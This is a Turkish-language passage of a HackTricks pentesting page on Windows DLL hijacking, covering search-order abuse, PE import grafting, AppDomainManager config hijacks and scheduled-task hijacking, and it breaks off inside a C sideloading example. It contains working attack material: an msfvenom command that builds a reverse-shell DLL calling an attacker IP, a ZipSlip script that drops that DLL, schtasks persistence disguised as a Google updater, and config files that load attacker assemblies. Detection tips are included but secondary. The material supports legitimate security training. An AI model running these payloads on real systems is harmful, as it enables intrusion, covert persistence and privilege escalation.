# DLL Hijacking

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

DLL Hijacking, güvenilir bir uygulamanın kötü amaçlı bir DLL yüklemesini sağlamak için uygulamanın davranışını değiştirmeyi içerir. Bu terim, **DLL Spoofing, Injection ve Side-Loading** gibi çeşitli taktikleri kapsar. Başlıca kod yürütmek ve kalıcılık sağlamak için, daha seyrek olarak da ayrıcalık yükseltmek için kullanılır. Burada ayrıcalık yükseltmeye odaklanılsa da hijacking yöntemi, hedef ne olursa olsun aynı kalır.

### <span class="translation-source-anchor" id="common-techniques"></span>Yaygın Teknikler

DLL hijacking için çeşitli yöntemler kullanılır; her birinin etkinliği, uygulamanın DLL yükleme stratejisine bağlıdır:<sup>[[4]](#references)</sup>

1. **DLL Replacement**: Gerçek bir DLL'yi kötü amaçlı bir DLL ile değiştirmek; isteğe bağlı olarak, özgün DLL'nin işlevselliğini korumak için DLL Proxying kullanmak.
2. **DLL Search Order Hijacking**: Uygulamanın arama düzeninden yararlanarak kötü amaçlı DLL'yi, meşru DLL'den önce aranan bir konuma yerleştirmek.
3. **Phantom DLL Hijacking**: Uygulamanın, var olmayan ancak gerekli olduğunu düşündüğü bir DLL yerine yüklemesi için kötü amaçlı bir DLL oluşturmak.
4. **DLL Redirection**: Uygulamayı kötü amaçlı DLL'ye yönlendirmek için `%PATH%` veya `.exe.manifest` / `.exe.local` dosyaları gibi arama parametrelerini değiştirmek.
5. **WinSxS DLL Replacement**: WinSxS dizinindeki meşru DLL'yi kötü amaçlı bir eşdeğeriyle değiştirmek; bu yöntem genellikle DLL side-loading ile ilişkilendirilir.
6. **Relative Path DLL Hijacking**: Kötü amaçlı DLL'yi, kopyalanmış uygulamayla birlikte kullanıcının kontrolündeki bir dizine yerleştirmek; bu, Binary Proxy Execution tekniklerine benzer.

Bir uygulama **kendi DLL yükleyicisini** de uygulayabilir. Ayrıcalıklı bir işlem, `Libraries` veya `Plugins` gibi bir alt dizindeki dosyaları listeleyip seçtiği bir DLL'yi, normal Windows DLL arama sırasından bağımsız olarak bir yardımcı bileşene iletebilir. Başka bir hesap tam olarak bu dizinde dosya oluşturabiliyorsa bunu incelenmesi gereken bir olasılık olarak değerlendirin: işlemin kimliğini, dizinin etkin ACL'sini, dosya seçme kuralını ve erişilebilir bir yükleme işlemini doğrulayın. Bir yürütülebilir dosyanın yanındaki yazılabilir bir dizin, işlemin bu dizinden DLL yüklediğini tek başına göstermez.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Kurulum sonrası PE import grafting

Klasik side-loading, güvenilir PE'yi değiştirmeden bırakır ve DLL adının çözümlenme biçiminden yararlanır. **Import grafting** ise güvenilir programın zaten yüklediği bir PE'yi değiştirir. Saldırgan, kendi kontrolündeki bir DLL için bir import tanımlayıcısı ve ilgili lookup/IAT girdileri ekler. Windows bu bağımlılığı özyinelemeli olarak çözümlerken eklenen DLL'yi eşler ve DLL'nin başlatma kodunu, bunun dışındaki yönleriyle meşru olan işlemin içinde çalıştırır. Bu, diskteki PE'nin değiştirilmesidir; canlı bir IAT işlev işaretçisini çalışma zamanında bir hook ile değiştirmekle aynı işlem değildir.<sup>[[31]](#references)[[32]](#references)</sup>

Değiştirilen PE, kullanıcının veya Task Scheduler'ın başlattığı yürütülebilir dosya yerine aradaki bir üretici DLL'si olabilir. Yeniden kullanılabilir bir işlem zinciri şöyledir:<sup>[[32]](#references)</sup>

1. Meşru yürütülebilir dosyayı ve bağımlılıklarını saldırganın kontrolündeki bir dizine kopyalayın.
2. Bir bağımlılığın import yapılarını, bağımlılığın beklenen export'larını ve normal davranışını koruyarak kötü amaçlı DLL'ye başvuracak şekilde yamalayın.
3. Meşru yürütülebilir dosyayı başlatacak bir autorun veya zamanlanmış görev yapılandırın. Yükleyici, değiştirilmiş bağımlılığı ve ardından yeni import edilen DLL'yi eşler. Görevleri listeleme hakkında bilgi için [Autorun Bileşenleriyle Ayrıcalık Yükseltme](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) bölümüne bakın.
4. Maliyetli işlemleri `DllMain` dışında tutun; gözlemlenen yükleyici bir worker thread oluşturmuş ve aşamalı şifre çözme işlemine orada devam etmiştir.

Üreticinin paketinin temiz olduğu ve import değişikliğinin kurulumdan sonra yapıldığı durumda bu, üretici tarafındaki bir tedarik zinciri ihlalinden farklıdır. Aşamalı dosyaların bulunduğu dizinde yalnızca ana EXE'yi değil, tüm modülleri inceleyin: bağımlılıkların import listelerini ve hash'lerini güvenilir olduğu bilinen bir kurulumla karşılaştırın, imzaları doğrulayın ve `C:\ProgramData` gibi beklenmedik, yazılabilir konumlardan başlatılan üretici ikili dosyalarını araştırın. Böyle bir dizindeki kopyalanmış bir crash reporter veya updater'a işaret eden zamanlanmış görev, araştırmayı ilerletmek için özellikle yararlı bir başlangıç noktasıdır.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager hijacking (`<exe>.config` + saldırgan assembly'si)

Güvenilir bir **.NET Framework** işleminin saldırgan kodunu yüklemesini sağlamanın tek yolu klasik DLL sideloading değildir. Hedef yürütülebilir dosya **managed** bir uygulamaysa CLR, yürütülebilir dosyanın adını taşıyan bir **uygulama yapılandırma dosyasına** da bakar (örneğin `Setup.exe.config`). Bu dosya özel bir **AppDomainManager** tanımlayabilir. Yapılandırma, EXE'nin yanına yerleştirilmiş ve saldırganın kontrolündeki bir assembly'ye işaret ediyorsa CLR, bu assembly'yi **uygulamanın normal kod akışından önce** yükler ve kod güvenilir işlemin içinde çalışır.<sup>[[24]](#references)</sup>

Microsoft'un .NET Framework yapılandırma şemasına göre özel yöneticinin kullanılması için hem `<appDomainManagerAssembly>` hem de `<appDomainManagerType>` bulunmalıdır.<sup>[[16]](#references)[[17]](#references)</sup>

En az gerekli yapılandırma:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimal yönetici:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Pratik notlar:
- Bu teknik **.NET Framework’e özgüdür**. Win32 DLL arama sırasına değil, CLR yapılandırma dosyası ayrıştırmasına dayanır.
- Ana uygulama gerçekten bir **yönetilen EXE** olmalıdır. Hızlı ön inceleme için `sigcheck -m target.exe` veya `corflags target.exe` kullanın ya da PE meta verilerinde **CLR Runtime Header** bulunup bulunmadığını kontrol edin.
- Yapılandırma dosyasının adı, yürütülebilir dosyanın adıyla tam olarak eşleşmelidir (`<binary>.config`) ve genellikle **EXE ile aynı dizinde** bulunur.
- Bu teknik, **imzalı Microsoft/tedarikçi ikili dosyalarıyla** kullanışlıdır; çünkü güvenilir EXE değiştirilmeden kalırken kötü amaçlı yönetilen assembly aynı süreç içinde çalışır.
- Zaten yazılabilir bir yükleyici/güncelleme dizinine erişiminiz varsa AppDomainManager hijacking **ilk aşama** olarak kullanılabilir; sonraki aşamalarda bunu klasik DLL sideloading veya reflective loading izleyebilir.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Yapılandırma dosyası aracılığıyla kullanılan imzalı AppDomainManager türü

Yukarıdaki olağan AppDomainManager yapılandırma hijacking yöntemi, saldırganın assembly’sini işaret eder. Farklı bir .NET Framework yolu ise ana uygulamayla aynı dizine yerleştirilmiş veya başka bir şekilde çözümlenebilir olan, yönetici türü saldırganın kontrolündeki yan dosya verilerini okuyan **imzalı bir assembly** kullanır. Saldırganın yine de yönetilen ana uygulamanın yanındaki `.exe.config` dosyasını ve ikincil dosyaları kontrol etmesi gerekir; seçilen assembly’nin imzalı olması, yapılandırma girdisini güvenli kılmaz. Yapılandırma mekanizması AppDomainManager’ın yerleşik bir davranışıdır; aşağıdaki imzalı tür üzerinden kurulan zincir ise NetamLoader analizinde gözlemlenmiştir.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Bu zincirde yapılandırma, `Microsoft.HostIntegration.Connectors` içinden `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` türünü seçer. Bu tür, başlatılırken uygulama dizininde `fabric.config` dosyasını arar. Bir `customType` girdisi `System.Resources.ResXResourceSet` türünü belirtir ve constructor argümanı olarak `Resources.resx` dosyasını sağlar; böylece saldırganın oluşturduğu bir yönetici DLL’sini dağıtmadan bir kaynak ayrıştırıcısına ulaşılır. Bunun için AppFabric ile ilişkili imzalı assembly’nin ve belirtilen framework sınıflarının hedefte çözümlenebilmesi gerekir; bu, her yönetilen EXE’nin evrensel bir özelliği değildir.<sup>[[35]](#references)</sup> Yapılandırılmış bir AppDomainManager ayrıca tam güvene sahip bir uygulama gerektirir; aksi hâlde CLR `TypeLoadException` fırlatır.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` içeriği yalnızca bir veri dosyası değil, deserialization işleminin gerçekleştiği noktadır; bkz. [RESX’ten BinaryFormatter ve XAML’e](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Bildirilen aşamada XAML yükleyicisi, AES anahtarını **tamamı küçük harfe dönüştürülmüş ana makine komut satırının** SHA-256 hash’inden türetiyor ve çözülmüş veri bloğunun ilk 16 baytını IV olarak kullanıyordu. Bu nedenle dosyaları farklı bir komut satırıyla yeniden çalıştırmak, sonraki XAML yüklenmeden önce şifre çözme işleminin başarısız olmasına yol açar.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>İndirici ve zamanlanmış görev önyükleyicisi olarak AppDomainManager

Pratik bir sızma yöntemi, güvenilir bir yönetilen EXE’yi hem kötü amaçlı bir `*.config` dosyasıyla hem de yalnızca **küçük bir önyükleyici** olarak çalışan kötü amaçlı bir AppDomainManager DLL’iyle eşleştirmektir:<sup>[[25]](#references)</sup>

1. Kullanıcı, `%USERPROFILE%\Downloads` gibi makul görünen bir konumdan imzalı bir .NET yükleyicisini veya güncelleyicisini başlatır.
2. Yanındaki config dosyası, CLR’nin saldırgana ait assembly’yi meşru uygulama mantığı başlamadan **önce** yüklemesine neden olur.
3. Kötü amaçlı manager bir **yol denetimi** yapar (örneğin, yalnızca ana makine EXE’si `Downloads` içinden çalışıyorsa devam eder ve ikinci aşamanın yalnızca `%LOCALAPPDATA%` içinden çalışmasına izin verir).
4. Denetim geçilirse gerçek payload’ı `%LOCALAPPDATA%\PerfWatson2.exe` gibi kullanıcının yazma iznine sahip olduğu bir yola indirir ve zamanlanmış bir görevle kalıcılık sağlar.

Bu varyant neden önemlidir:
- İmzalı ana makine EXE’si değişmeden kalır; dolayısıyla yalnızca ana ikili dosyanın hash’ini alan bir triyaj, ele geçirilmeyi gözden kaçırabilir.
- Basit **yol tabanlı analizden kaçınma** yaygındır: ZIP/EXE/DLL üçlüsünü Desktop, Temp veya bir sandbox yoluna taşımak zinciri kasıtlı olarak bozabilir.
- İlk aşamadaki AppDomainManager DLL’i küçük ve az belirti veren bir dosya olarak kalabilir; gerçek implant ise daha sonra indirilir.

Bu yöntemde sık görülen asgari kalıcılık örneği:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notlar:
- ` /rl highest`, o kullanıcı/oturum için **kullanılabilir en yüksek** yetki düzeyi anlamına gelir; tek başına SYSTEM düzeyine yükseltmeyi garanti etmez.
- Operatörler ikisini sık sık birlikte kullansa da bu teknik, klasik eksik DLL arama sırası hijacking yönteminden ziyade **.NET yapılandırmasının kötüye kullanılması yoluyla çalıştırma/kalıcılık** olarak sınıflandırılmaya daha uygundur.

Tespit için incelenecek göstergeler:
- **ZIP çıkarma yollarından**, `Downloads`, `%TEMP%` veya kullanıcının yazma iznine sahip olduğu diğer klasörlerden başlatılan ve **aynı konumda** bir `<exe>.config` dosyası bulunan imzalı .NET yürütülebilir dosyaları.
- Eylemi `%LOCALAPPDATA%`, `%APPDATA%` veya `Downloads` içine işaret eden ve adları tarayıcı ya da üretici güncelleyicilerini taklit eden yeni zamanlanmış görevler.
- Hemen başka bir EXE indirip ardından `schtasks.exe` başlatan, kısa ömürlü yönetilen önyükleme süreçleri.
- Yürütülebilir dosyanın yolu beklenen bir kullanıcı profili diziniyle eşleşmediğinde erken sonlanan örnekler.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Sideload zincirini yeniden başlatmak için mevcut bir zamanlanmış görevi ele geçirme

Kalıcılık açısından yalnızca **yeni bir görev oluşturmaya** bakmayın. Bazı saldırgan gruplar, meşru bir yükleyicinin **normal bir güncelleyici görevi** oluşturmasını bekler ve ardından **görev eylemini yeniden yazar**; böylece mevcut ad, oluşturan kişi ve tetikleyici savunma ekiplerine tanıdık gelmeye devam eder.

Yeniden kullanılabilir iş akışı:
1. Meşru yazılımı yükleyip çalıştırın ve normalde oluşturduğu görevi belirleyin.
2. Görevin XML dosyasını dışa aktarın ve mevcut `<Exec><Command>` / `<Arguments>` değerlerini not edin.<sup>[[23]](#references)</sup>
3. Yalnızca eylemi değiştirerek görevin, kullanıcının yazma iznine sahip olduğu bir hazırlık dizininden **güvenilir ana makine EXE dosyanızı** başlatmasını sağlayın; bu dosya daha sonra gerçek payload'ı side-load veya AppDomain-load yöntemiyle yükler.
4. Dikkat çeken yeni bir kalıcılık artifaktı oluşturmak yerine görevi aynı adla yeniden kaydedin.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Neden daha az dikkat çeker:
- Görev adı hâlâ meşru görünebilir (örneğin bir üretici güncelleyicisi).
- Görevi **Task Scheduler hizmeti** başlatır; bu nedenle üst süreç ve ata süreç doğrulaması, `explorer.exe` yerine çoğu zaman beklenen zamanlama zincirini görür.
- Yalnızca **yeni görev adlarını** arayan DFIR ekipleri, kaydı zaten mevcut olan ancak eylemi artık `%LOCALAPPDATA%`, `%APPDATA%` veya saldırganın kontrolündeki başka bir yola işaret eden bir görevi gözden kaçırabilir.

Hızlı araştırma noktaları:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- `C:\Windows\System32\Tasks\*` XML dosyalarını ve `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` meta verilerini bir referans durumla karşılaştırın.
- **Üretici güncelleyicisi gibi görünen bir görev** **kullanıcının yazabildiği dizinlerden** çalıştırıldığında veya aynı dizinde bir `*.config` dosyası bulunan bir .NET EXE başlattığında uyarı oluşturun.

> [!TIP]
> DLL sideloading üzerine HTML aşamalandırma, AES-CTR yapılandırmaları ve .NET implantları ekleyen adım adım bir zincir için aşağıdaki iş akışını inceleyin.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Sideload edilen bir aşamayı hizmetin komut satırına bağlama

Sideload edilen bir DLL, beklenen ana bilgisayar EXE dosyası ve DLL adından daha fazlasını gerektirebilir. Mandiant, payload şifre çözme işlemini bir komut satırı argümanına ve ana bilgisayar çalıştırılabilir dosyasının adına bağlayan bir yükleyici tanımladı.<sup>[[33]](#references)</sup> Daha sonraki, hizmet destekli bir zincirde, kopyalanmış meşru bir ana bilgisayar yanındaki `mscoree.dll` dosyasını yükledi; bu DLL, `LockClrVersion` işlevini dışa aktarıyor ve gömülü aşamasının şifresini ancak hizmet argümanından ve ana bilgisayar çalıştırılabilir dosyasının temel adından bir AES-128 anahtarı türettikten sonra çözüyordu. Her girdi 16 bayta kısaltılıyor veya NUL ile dolduruluyordu; bayt bazındaki anahtar `argument XOR embedded_key XOR executable_basename` idi. Ardından payload, dolgu kullanılmadan AES-CBC ile çözülüyordu. DLL yine yüklense bile ana bilgisayarın adını değiştirmek veya onu beklenen argüman olmadan başlatmak anahtarı değiştirir ve bu aşamanın şifresinin çözülmesini engeller. Bu varyantı yeniden oluştururken veya analiz ederken komut satırı argümanını ve temel adı aynen koruyun.<sup>[[34]](#references)</sup>

Bu, yeni bir DLL arama sırası kuralı veya tek başına bir ayrıcalık yükseltme yöntemi değil, **olağan DLL side-loading üzerine eklenmiş bir payload koşuludur**. Ortaya çıkan ayrıcalık düzeyini hizmetin güvenlik bağlamı belirler. [GitHub issue/dosya C2 iş akışı](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md), sonraki aktarım yöntemini ayrı olarak belgelendirir.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Eksik DLL'leri bulma

Bir sistemde eksik DLL'leri bulmanın en yaygın yolu, sysinternals'ın [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) aracını çalıştırıp **aşağıdaki 2 filtreyi** **ayarlamaktır**:

![Yaygın Teknikler - Eksik DLL'leri bulma: Bir sistemde eksik DLL'leri bulmanın en yaygın yolu, sysinternals'ın procmon aracını çalıştırıp aşağıdaki 2 filtreyi ayarlamaktır](<../../../images/image (961).png>)

![Yaygın Teknikler - Eksik DLL'leri bulma: Bir sistemde eksik DLL'leri bulmanın en yaygın yolu, sysinternals'ın procmon aracını çalıştırıp aşağıdaki 2 filtreyi ayarlamaktır](<../../../images/image (230).png>)

ve yalnızca **Dosya Sistemi Etkinliği**'ni göstermektir:

![Yaygın Teknikler - Eksik DLL'leri bulma: ve yalnızca Dosya Sistemi Etkinliği'ni göstermektir](<../../../images/image (153).png>)

**Genel olarak eksik DLL'leri** arıyorsanız bunu **birkaç saniye** çalışır durumda **bırakın**.\
**Belirli bir çalıştırılabilir dosyanın içinde eksik bir DLL** arıyorsanız **"Process Name" "contains" `<exec name>`** gibi başka bir filtre ayarlayın, dosyayı çalıştırın ve olay yakalamayı durdurun.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Eksik DLL'lerden yararlanma

Ayrıcalıkları yükseltmek için **ayrıcalıklı bir sürecin yüklemeye çalıştığı bir DLL'yi**, yazabildiğiniz bir konumda arayın. Bu durum, meşru DLL'yi içeren dizinden önce aranan bir dizini kontrol ettiğinizde veya istenen DLL mevcut olmadığında ve aranan dizinlerden birine yazabildiğinizde ortaya çıkabilir.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL arama sırası

**DLL'lerin tam olarak nasıl yüklendiğini** [**Microsoft belgelerinde**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **bulabilirsiniz.**

**Windows uygulamaları**, belirli bir sıraya uyarak **önceden tanımlanmış arama yollarını** izleyip DLL'leri arar. DLL hijacking sorunu, zararlı bir DLL bu dizinlerden birine, gerçek DLL'den önce yüklenmesini sağlayacak biçimde yerleştirildiğinde ortaya çıkar. Bunu önlemenin bir yolu, uygulamanın ihtiyaç duyduğu DLL'lere başvururken mutlak yollar kullanmasını sağlamaktır.

Aşağıda **32-bit sistemlerde DLL arama sırasını** görebilirsiniz:

1. Uygulamanın yüklendiği dizin.
2. Sistem dizini. Bu dizinin yolunu almak için [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) işlevini kullanın.(_C:\Windows\System32_)
3. 16 bit sistem dizini. Bu dizinin yolunu alan bir işlev yoktur, ancak dizin aranır. (_C:\Windows\System_)
4. Windows dizini. Bu dizinin yolunu almak için [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) işlevini kullanın.
   1. (_C:\Windows_)
5. Geçerli dizin.
6. PATH ortam değişkeninde listelenen dizinler. Bunun, **App Paths** kayıt defteri anahtarıyla belirtilen uygulamaya özel yolu içermediğini unutmayın. DLL arama yolu hesaplanırken **App Paths** anahtarı kullanılmaz.

Bu, **SafeDllSearchMode** etkin olduğunda kullanılan **varsayılan** arama sırasıdır. Devre dışı bırakıldığında geçerli dizin ikinci sıraya yükselir. Bu özelliği devre dışı bırakmak için **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** kayıt defteri değerini oluşturun ve 0 olarak ayarlayın (varsayılan olarak etkindir).

[**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) işlevi **LOAD_WITH_ALTERED_SEARCH_PATH** ile çağrılırsa arama, **LoadLibraryEx** işlevinin yüklediği çalıştırılabilir modülün dizininde başlar.

Son olarak, bir DLL adı yerine mutlak yolu kullanılarak yüklenebilir. Bu durumda Windows, DLL'nin kendisi için yalnızca o yola bakar; adıyla istenen bağımlılıklar ise geçerli arama sırasını izlemeye devam eder.

Arama sırasını değiştirmenin başka yolları da vardır, ancak bunları burada açıklamayacağım.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>İsteğe bağlı bir dosya yazma işlemini eksik DLL hijacking ile zincirleme

**İlgili teknik:** [ayrıcalıklı düzeltme işlemine karşı oplock ile zamanlanan bağlama noktası değiştirme](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Sürecin aradığı ancak bulamadığı DLL adlarını toplamak için **ProcMon** filtrelerini (`Process Name` = hedef EXE, `Path` `.dll` ile biter, `Result` = `NAME NOT FOUND`) kullanın.<sup>[[14]](#references)</sup>
2. İkili dosya bir **zamanlama/hizmet** kapsamında çalışıyorsa bu adlardan birini taşıyan DLL'yi **uygulama dizinine** (arama sırasındaki 1 numaralı konum) bırakmak, DLL'nin bir sonraki çalıştırmada yüklenmesini sağlar. Bir .NET tarayıcısı örneğinde süreç, gerçek kopyayı `C:\Program Files\dotnet\fxr\...` konumundan yüklemeden önce `C:\samples\app\` içinde `hostfxr.dll` dosyasını arıyordu.
3. Herhangi bir dışa aktarıma sahip bir payload DLL'si (ör. reverse shell) oluşturun: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Elinizdeki yöntem **ZipSlip tarzı isteğe bağlı bir dosya yazma** ise DLL'nin uygulama klasörüne yerleşmesi için çıkarma dizininin dışına çıkan bir girdiye sahip ZIP dosyası hazırlayın:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Arşivi izlenen gelen kutusuna/paylaşıma iletin; zamanlanmış görev işlemi yeniden başlattığında işlem, kötü amaçlı DLL’yi yükler ve kodunuzu hizmet hesabı olarak çalıştırır.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Yapılandırma aracılığıyla DLL side-load dizinine dosya yerleştirme

Bir istemcinin indirilen dosyaları nereye kaydedeceğini yalnızca yürütülebilir dosya güncelleme manifesti değil, uzaktan alınan bir **varlık yapılandırması** da belirleyebilir. 16.10 öncesindeki etkilenen Windows Sogou Input Method sürümlerinde `SGTool.exe --appid=scdreg -update`, markalı sözlük simgelerinin yapılandırmasını HTTP üzerinden alıyordu. Yanıt, anahtarı ve IV’si `SGTool.exe` içine gömülü olan AES-256-CBC’yi kullanıyordu; dolayısıyla şifreleme, sunucunun kimliğini doğrulamıyordu. DNS çözümlemesini veya HTTP yanıtını kontrol eden bir saldırgan, bunun yerine şifrelenmiş bir yapılandırma sunabilirdi. Yapılandırmadaki indirme URL’leri, bunlarla eşleşen `md5` değerleri ve `icon` hedef alanları birlikte değiştirilebilirdi; sağlama toplamı, dosyaların üreticiden geldiğini değil, saldırganın seçtiği dosyaları doğruluyordu.<sup>[[36]](#references)</sup>

**Yapılandırma alanı → kaydedilen dosya → çalıştırma tetikleyicisi** zincirini izleyin. Bu örnekte, sahte simge girdileri imzalı bir yürütülebilir dosyayı `\SogouInput\Components\SogouComMgr.exe`, bir DLL’yi ise `\SogouInput\Components\libcef.dll` olarak kaydediyordu. Daha sonra gerçekleşen bir bileşen kurulumu veya yüklemesi, değiştirilmiş yöneticiyi başlatıyor; yönetici de yanındaki DLL’yi yüklüyordu. Alternatif olarak, meşru yönetici `-invoke BizCenterComBundle BizCenterCom` işlemini yürütürken sürüm numarası içeren bir `\Components\biz_center\<version_number>\` dizinindeki hazırlanmış yardımcı yürütülebilir dosyayı başlatabiliyor; yardımcı dosya da yanındaki DLL’yi side-load ediyordu. Bu yollar aynı anda kullanılamaz: ilki, ikincinin ihtiyaç duyduğu yöneticiyi değiştirir. Her iki yol da uygulamanın çalışmasını bozabilir ve yeni bir bileşen sürümü, hazırlanmış sürüm numaralı dizini atlayabilir. Kod, bileşenin bağlamında çalışır; bu bağlamın ayrıcalıkları kendiliğinden yükseltilmiş değildir. Kimliği doğrulanmamış meta veri/sağlama toplamı sınırıyla ilgili olarak [otomatik güncelleyici ele geçirme](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system) bölümüne bakın.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>RTL_USER_PROCESS_PARAMETERS.DllPath aracılığıyla sideloading’i zorlamak

Yeni oluşturulan bir işlemin DLL arama yolunu öngörülebilir biçimde etkilemenin gelişmiş bir yolu, işlem ntdll’nin yerel API’leriyle oluşturulurken RTL_USER_PROCESS_PARAMETERS içindeki DllPath alanını ayarlamaktır. Burada saldırganın kontrol ettiği bir dizin sağlanırsa, içe aktarılan bir DLL’yi adına göre çözümleyen (mutlak yol kullanmayan ve güvenli yükleme bayraklarını kullanmayan) hedef işlem, kötü amaçlı bir DLL’yi bu dizinden yüklemeye zorlanabilir.

Temel fikir
- İşlem parametrelerini RtlCreateProcessParametersEx ile oluşturun ve kontrol ettiğiniz klasörü (örneğin dropper/unpacker dosyanızın bulunduğu dizini) gösteren özel bir DllPath sağlayın.
- İşlemi RtlCreateUserProcess ile oluşturun. Hedef ikili dosya bir DLL’yi adına göre çözümlediğinde yükleyici, çözümleme sırasında sağlanan bu DllPath’i dikkate alır; böylece kötü amaçlı DLL hedef EXE ile aynı konumda olmasa bile güvenilir biçimde sideloading yapılabilir.

Notlar/sınırlamalar
- Bu, oluşturulan alt işlemi etkiler; yalnızca geçerli işlemi etkileyen SetDllDirectory’den farklıdır.
- Hedef, bir DLL’yi adına göre içe aktarmalı veya LoadLibrary ile yüklemelidir (mutlak yol kullanmamalı ve LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories kullanmamalıdır).
- KnownDLLs ve kod içine sabitlenmiş mutlak yollar ele geçirilemez. Yönlendirilmiş export’lar ve SxS, öncelik sırasını değiştirebilir.

Asgari C örneği (ntdll, geniş karakterli dizeler, basitleştirilmiş hata işleme):

<details>
<summary>Tam C örneği: RTL_USER_PROCESS_PARAMETERS.DllPath aracılığıyla DLL sideloading’i zorlamak</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
